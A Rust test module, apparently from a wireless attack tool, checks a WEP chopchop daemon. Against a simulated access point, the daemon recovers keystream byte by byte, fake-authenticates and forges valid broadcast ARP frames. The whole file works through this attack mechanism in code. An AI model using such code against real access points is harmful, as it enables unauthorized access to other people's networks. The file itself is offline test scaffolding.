    fn daemon(probe: Option<ChopProbe>, log: Option<LogSink>) -> (WepChopChop, ForgedHolder) {
        let holder = ForgedHolder::default();
        let chop = WepChopChop::new(
            target(),
            OUR,
            Box::new({
                let holder = holder.0.clone();
                move |forged| holder.lock().unwrap().push(forged)
            }),
            probe,
            log,
        );
        (chop, holder)
    }

    #[derive(Default)]
    struct ForgedHolder(Arc<Mutex<Vec<Vec<u8>>>>);

    /// A daemon with the chop target's IV/KeyID preset (the baseline's
    /// `_daemon` preset), active, and the RX watcher armed on `iface`.
    fn armed(chop: &mut WepChopChop, iface: &mut dyn RadioInterface) {
        chop.inner.lock().unwrap().active = true;
        chop.cur_iv = IV.to_vec();
        chop.cur_keyid = 0;
        // The relay path needs the RX watcher registered (the baseline calls
        // _rx_cb directly; here the registered callback is the real path).
        let state = Arc::clone(&chop.inner);
        let id =
            iface.register_rx_callback(Arc::new(move |pkt: Packet| rx_relay(&state, OUR, pkt)));
        chop.subscription = Some(id);
    }

    /// The forged frame decrypts (key abcde) to a well-formed broadcast ARP
    /// from us with a valid ICV, i.e. one the AP will relay.
    fn assert_valid_forged_arp(forged: &[u8]) {
        let hdr = header_len(forged[0], forged[1]);
        let body = &forged[hdr..];
        assert_eq!(&forged[16..22], &BROADCAST); // broadcast DA (a real ARP req)
        assert_eq!(&body[..3], &IV); // reused the target's IV
        let mut key = IV.to_vec();
        key.extend_from_slice(&KEY);
        let kstream = rc4_keystream(&key, body.len() - 4);
        let plain: Vec<u8> = body[4..].iter().zip(&kstream).map(|(c, k)| c ^ k).collect();
        let snap_arp = [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x08, 0x06];
        assert_eq!(&plain[..8], &snap_arp);
        assert_eq!(&plain[16..22], &OUR); // sender = our STA
        let (head, tail) = plain.split_at(plain.len() - 4);
        assert_eq!(tail, &icv(head)); // valid ICV
    }

    // ---- the simulated relaying AP (the live mechanism, offline) -------------

    /// A fake iface whose send plays the AP: decrypt the sent frame's WEP body;
    /// if the ICV is valid, 'relay' it back as a FromDS frame echoing the DA
    /// tag we stamped, exactly how the daemon learns which guess was accepted.
    /// `min_relay` models the drop-short wall: ciphers shorter than it are
    /// dropped (never relayed), so the chop stalls there.
    #[derive(Clone)]
    struct RelayingIface {
        min_relay: usize,
        subs: Arc<Mutex<Vec<RxCallback>>>,
    }

    impl RelayingIface {
        fn new(min_relay: usize) -> Self {
            Self { min_relay, subs: Arc::new(Mutex::new(Vec::new())) }
        }
        fn relay(&self, frame: &[u8]) {
            if frame.len() < 24 {
                return; // auth/assoc frames never relay
            }
            let da = &frame[16..22]; // Addr3 (DA) of our ToDS frame
            let body = &frame[24..];
            if body.len() < 4 {
                return;
            }
            let ct = &body[4..]; // skip IV(3)+KeyID(1)
            if ct.len() < self.min_relay {
                return; // too short → the AP drops it
            }
            let mut key = IV.to_vec();
            key.extend_from_slice(&KEY);
            let ks = rc4_keystream(&key, ct.len());
            let plain: Vec<u8> = ct.iter().zip(&ks).map(|(c, k)| c ^ k).collect();
            if crc32(&plain) != CRC32_RESIDUE {
                return; // bad ICV → AP drops it
            }
            // Relay: FromDS, Addr1=DA(tag), Addr2=BSSID, Addr3=SA(our STA).
            let mut relay = vec![0x08, 0x42, 0x00, 0x00];
            relay.extend_from_slice(da);
            relay.extend_from_slice(&BSSID_B);
            relay.extend_from_slice(&OUR);
            relay.extend_from_slice(&[0x00, 0x00]);
            relay.extend_from_slice(body);
            for callback in self.subs.lock().unwrap().iter() {
                callback(raw_packet(relay.clone()));
            }
        }
    }

    impl RadioInterface for RelayingIface {
        fn current_channel(&self) -> Channel {
            Channel::new(6)
        }
        fn set_channel(&mut self, _channel: Channel) -> std::io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> std::io::Result<()> {
            self.relay(frame);
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8]) -> std::io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let mut subs = self.subs.lock().unwrap();
            subs.push(callback);
            subs.len() as u64
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            let mut subs = self.subs.lock().unwrap();
            if (id as usize) <= subs.len() {
                subs.remove(id as usize - 1);
            }
        }
    }

    /// A fake-auth forced associated (the baseline's `_associated_fake_auth`).
    fn associated_auth() -> WepFakeAuth {
        let auth = WepFakeAuth::new(target(), Some(OUR), Duration::from_millis(5), None);
        auth.testing_force_associated();
        auth
    }

    /// A daemon wired to a simulated AP that walls at `min_relay`
    /// (drop-short), for the wall paths: AP-brute (ARP) and IP header
    /// reconstruction.
    fn walled(min_relay: usize) -> (WepChopChop, ForgedHolder, RelayingIface) {
        let (mut chop, holder) = daemon(None, None);
        let mut iface = RelayingIface::new(min_relay);
        armed(&mut chop, &mut iface);
        chop.send_interval = Duration::ZERO;
        chop.drain = Duration::ZERO;
        (chop, holder, iface)
    }

    // ---- byte-walk: linear recovery, identity read from each relay -----------

    #[test]
    fn chop_and_forge_recovers_and_forges_valid_arp() {
        let cipher = arp_cipher([10, 0, 0, 5], [10, 0, 0, 1]);
        let (mut chop, _holder) = daemon(Some(sim_probe()), None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        let mut auth = associated_auth();
        let forged = chop.chop_and_forge(&cipher, &mut iface, &mut auth).expect("forged");
        assert_valid_forged_arp(&forged);
    }

    #[test]
    fn chop_and_forge_none_when_ap_silent() {
        let cipher = arp_cipher([10, 0, 0, 5], [10, 0, 0, 1]);
        let (mut chop, _holder) = daemon(Some(Box::new(|_body: &[u8]| None)), None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        let mut auth = associated_auth();
        // No byte relays at full length → gap is the whole tail (>1 byte) → give up.
        assert!(chop.chop_and_forge(&cipher, &mut iface, &mut auth).is_none());
    }

    #[test]
    fn chop_and_forge_aborts_on_relayed_sentinel() {
        // If the AP relays the bad-ICV sentinel, it doesn't discard invalid
        // frames: chopchop can't work; we bail (and log), not loop forever.
        let cipher = arp_cipher([10, 0, 0, 5], [10, 0, 0, 1]);
        let (logs, log) = collector();
        let (mut chop, _holder) = daemon(Some(Box::new(|_body: &[u8]| Some(SENTINEL))), Some(log));
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        let mut auth = associated_auth();
        assert!(chop.chop_and_forge(&cipher, &mut iface, &mut auth).is_none());
        assert!(logs.lock().unwrap().iter().any(|line| line.contains("bad-ICV")));
    }

    #[test]
    fn tag_and_read_back_recovers_keystream_end_to_end() {
        // The whole mechanism, offline: the daemon stamps each guess into the
        // DA, the simulated AP relays only the valid-ICV one (echoing that
        // DA), and the daemon reads the guess back out of the relay's Addr1
        // (no inference, no DFS) recovering the keystream and forging a valid
        // ARP.
        let cipher = arp_cipher([10, 0, 0, 5], [10, 0, 0, 1]);
        let (mut chop, _holder) = daemon(None, None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        chop.send_interval = Duration::ZERO;
        chop.drain = Duration::ZERO;
        let mut auth = associated_auth();
        let forged = chop.chop_and_forge(&cipher, &mut iface, &mut auth).expect("forged");
        assert_valid_forged_arp(&forged);
    }

    #[test]
    fn chop_to_wall_then_ap_brute_recovers_boundary_byte() {
        // The AP walls just inside the sender MAC (won't relay a 16-byte
        // cipher): chopping stalls at 17, leaving the ARP header known
        // [0..15] and ONE unknown byte [16], recovered by the forged-ARP
        // AP-brute, then CRC-confirmed.
        let cipher = arp_cipher([10, 0, 0, 5], [10, 0, 0, 1]);
        let (mut chop, _holder, mut iface) = walled(17);
        let mut auth = associated_auth();
        let forged = chop.chop_and_forge(&cipher, &mut iface, &mut auth).expect("forged");
        assert_valid_forged_arp(&forged);
    }

    #[test]
    fn recovers_ip_seed_via_header_reconstruction() {
        // A broadcast IP datagram (not ARP) where the AP relays down to a
        // 12-byte cipher: chopping recovers bytes 12..end, and the hidden IP
        // header [0..11] is reconstructed offline (brute version/IHL + TOS,
        // computed total-length, confirmed by the frame's own CRC), then we
        // forge the usual broadcast ARP.
        let cipher = ip_cipher();
        let (mut chop, _holder, mut iface) = walled(12);
        let mut auth = associated_auth();
        let forged = chop.chop_and_forge(&cipher, &mut iface, &mut auth).expect("forged");
        assert_valid_forged_arp(&forged);
    }

    #[test]
    fn loop_picks_seed_from_store_and_chops_end_to_end() {
        // Drive the real loop (not just chop_and_forge): it must pull a seed
        // from the store's chop_candidates, associate, chop, and hand off.
        // (The baseline's copy of this test is @slow-marked with stale
        // log-shape assertions — "forging packet"/"ChopChop packet forged" —
        // that the current source no longer emits; the Rust mirror asserts
        // the source's actual strings: "forging an ARP" + "ARP forged".)
        let cipher = arp_cipher([10, 0, 0, 5], [10, 0, 0, 1]);
        let mut frame = vec![0x08, 0x42, 0x00, 0x00];
        frame.extend_from_slice(&BROADCAST);
        frame.extend_from_slice(&BSSID_B);
        frame.extend_from_slice(&OUR);
        frame.extend_from_slice(&[0x00, 0x00]);
        frame.extend_from_slice(&IV);
        frame.push(0x00);
        frame.extend_from_slice(&cipher); // 68B captured broadcast

        let holder: Arc<Mutex<Option<Vec<u8>>>> = Arc::new(Mutex::new(None));
        let holder_cb = holder.clone();
        let (logs, log) = collector();
        let mut iface = RelayingIface::new(0);
        let mut daemon = WepChopChop::new(
            target(),
            OUR,
            Box::new(move |forged| *holder_cb.lock().unwrap() = Some(forged)),
            Some(sim_probe()),
            Some(log),
        );
        daemon.send_interval = Duration::ZERO;
        daemon.drain = Duration::ZERO;
        daemon.start(&mut iface);
        let mut auth = associated_auth();
        let store = FrameStore { frames: vec![frame] };
        // The deterministic sim probe succeeds on the first seed: run() picks
        // → associates → chops → hands off → returns on its own.
        let stop = AtomicBool::new(false);
        daemon.run(&mut iface, &mut auth, &store, &stop);

        let forged = holder.lock().unwrap().clone().expect("handed off");
        assert_valid_forged_arp(&forged);
        let lines = logs.lock().unwrap();
        assert!(lines.iter().any(|line| line.contains("forging an ARP")));
        assert!(lines.iter().any(|line| line.contains("ARP forged")));
    }

    /// A store serving fixed captured frames (the baseline's
    /// `SimpleNamespace(chop_candidates=...)`).
    struct FrameStore {
        frames: Vec<Vec<u8>>,
    }

    impl WepStore for FrameStore {
        fn arp_candidates(&self, _bssid: &str) -> Vec<Vec<u8>> {
            Vec::new()
        }
        fn unique_count(&self, _bssid: &str) -> u64 {
            0
        }
        fn chop_candidates(&self, _bssid: &str) -> Vec<Vec<u8>> {
            self.frames.clone()
        }
    }

    #[test]
    fn succeed_hands_forged_arp_to_campaign_and_stops() {
        let cipher = arp_cipher([192, 168, 1, 50], [192, 168, 1, 1]);
        let (mut chop, holder) = daemon(Some(sim_probe()), None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        let mut auth = associated_auth();
        let forged = chop.chop_and_forge(&cipher, &mut iface, &mut auth).expect("forged");
        chop.succeed(forged.clone(), &mut iface);
        assert!(!chop.is_active()); // immediate handoff stopped it
        let calls = holder.0.lock().unwrap();
        assert_eq!(calls.len(), 1);
        assert_eq!(calls[0], forged);
        assert_valid_forged_arp(&calls[0]);
    }

    #[test]
    fn stop_halts_an_in_flight_byte_walk() {
        // Regression: clicking Stop IVs calls campaign.stop() → chop.stop();
        // the long byte-walk must actually end (not orphan after the buttons
        // hide).
        let mut captured = vec![0x08, 0x42, 0x00, 0x00];
        captured.extend_from_slice(&BROADCAST);
        captured.extend_from_slice(&[0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x06]);
        captured.extend_from_slice(&OUR);
        captured.extend_from_slice(&[0x00, 0x00]);
        captured.extend_from_slice(&IV);
        captured.push(0x00);
        captured.extend(std::iter::repeat_n(0u8, 40)); // 68B broadcast WEP

        let calls_seen = Arc::new(AtomicUsize::new(0));
        let seen_cb = calls_seen.clone();
        let mut daemon = WepChopChop::new(
            target(),
            OUR,
            Box::new(|_forged| {}),
            Some(Box::new(move |_body: &[u8]| -> Option<u16> {
                // Never relays → keeps the walk going (slowly).
                seen_cb.fetch_add(1, Ordering::SeqCst);
                thread::sleep(Duration::from_millis(30));
                None
            })),
            None,
        );
        let mut iface = RelayingIface::new(0);
        daemon.start(&mut iface);
        assert!(daemon.is_active());

        // The walk runs on its own thread; the stop lands mid-walk through
        // the shared RX state (the campaign's request_stop edge).
        let inner = Arc::clone(&daemon.inner);
        let stop_watch = Arc::clone(&inner);
        std::thread::scope(|scope| {
            scope.spawn(move || {
                daemon.run(
                    &mut RelayingIface::new(0),
                    &mut associated_auth(),
                    &FrameStore { frames: vec![captured] },
                    &AtomicBool::new(false),
                );
            });
            for _ in 0..100 {
                if calls_seen.load(Ordering::SeqCst) > 0 {
                    break;
                }
                thread::sleep(Duration::from_millis(10));
            }
            assert!(calls_seen.load(Ordering::SeqCst) > 0); // in-flight
            stop_watch.lock().unwrap().active = false;
        });
        assert!(!inner.lock().unwrap().active);
    }

    // ---- the live-AP RX matcher: read the guess out of the relay's MAC tag ----

    fn relay_frame(tag: [u8; 4], guess: u16, sa: [u8; 6], fc1: u8, fc0: u8) -> Vec<u8> {
        // A FromDS data frame whose Addr1 (RA) is the multicast tag we stamped.
        let b1 = (tag[0] & 0xfe) | u8::from(guess != SENTINEL);
        let mut frame = vec![fc0, fc1, 0x00, 0x00];
        frame.extend_from_slice(&[0xff, b1, tag[1], tag[2], tag[3], (guess & 0xff) as u8]);
        frame.extend_from_slice(&BSSID_B);
        frame.extend_from_slice(&sa);
        frame.extend_from_slice(&[0x00, 0x00]);
        frame.extend_from_slice(&[0xab, 0xcd, 0xef, 0x00]);
        frame.extend(std::iter::repeat_n(0x00, 40));
        frame
    }

    #[test]
    fn rx_reads_guess_from_tagged_relay() {
        let (mut chop, _holder) = daemon(None, None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        chop.inner.lock().unwrap().cur_tag = [0x12, 0x34, 0x56, 0x78];
        rx_relay(
            &chop.inner,
            OUR,
            raw_packet(relay_frame([0x12, 0x34, 0x56, 0x78], 0x6b, OUR, 0x42, 0x08)),
        );
        let inner = chop.inner.lock().unwrap();
        assert_eq!(inner.relayed_guess, Some(0x6b));
        assert!(!inner.sentinel_relayed);
    }

    #[test]
    fn rx_ignores_relay_with_a_different_tag() {
        // A stale relay from the PREVIOUS byte carries that position's
        // (different) random tag → must be ignored (this is what killed the
        // old echo bug).
        let (mut chop, _holder) = daemon(None, None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        chop.inner.lock().unwrap().cur_tag = [0x12, 0x34, 0x56, 0x78];
        let other = [0x12, 0x99, 0x56, 0x78]; // byte-1 differs
        rx_relay(&chop.inner, OUR, raw_packet(relay_frame(other, 0x6b, OUR, 0x42, 0x08)));
        assert_eq!(chop.inner.lock().unwrap().relayed_guess, None);
    }

    #[test]
    fn rx_ignores_non_matching() {
        let (mut chop, _holder) = daemon(None, None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        let tag = [0x12, 0x34, 0x56, 0x78];
        chop.inner.lock().unwrap().cur_tag = tag;
        // SA not us
        rx_relay(
            &chop.inner,
            OUR,
            raw_packet(relay_frame(tag, 0x6b, [0x02, 0x00, 0x00, 0x00, 0x00, 0x99], 0x42, 0x08)),
        );
        // ToDS
        rx_relay(&chop.inner, OUR, raw_packet(relay_frame(tag, 0x6b, OUR, 0x41, 0x08)));
        // mgmt
        rx_relay(&chop.inner, OUR, raw_packet(relay_frame(tag, 0x6b, OUR, 0x42, 0x80)));
        assert_eq!(chop.inner.lock().unwrap().relayed_guess, None);
    }

    #[test]
    fn rx_relayed_sentinel_flags_non_vulnerable_ap() {
        // A relayed sentinel (byte-1 LSB clear) means the AP forwarded a
        // bad-ICV frame → set the flag, do NOT treat its address byte as a
        // recovered guess.
        let (mut chop, _holder) = daemon(None, None);
        let mut iface = RelayingIface::new(0);
        armed(&mut chop, &mut iface);
        let tag = [0x12, 0x34, 0x56, 0x78];
        chop.inner.lock().unwrap().cur_tag = tag;
        rx_relay(&chop.inner, OUR, raw_packet(relay_frame(tag, SENTINEL, OUR, 0x42, 0x08)));
        let inner = chop.inner.lock().unwrap();
        assert!(inner.sentinel_relayed);
        assert_eq!(inner.relayed_guess, None);
    }
}
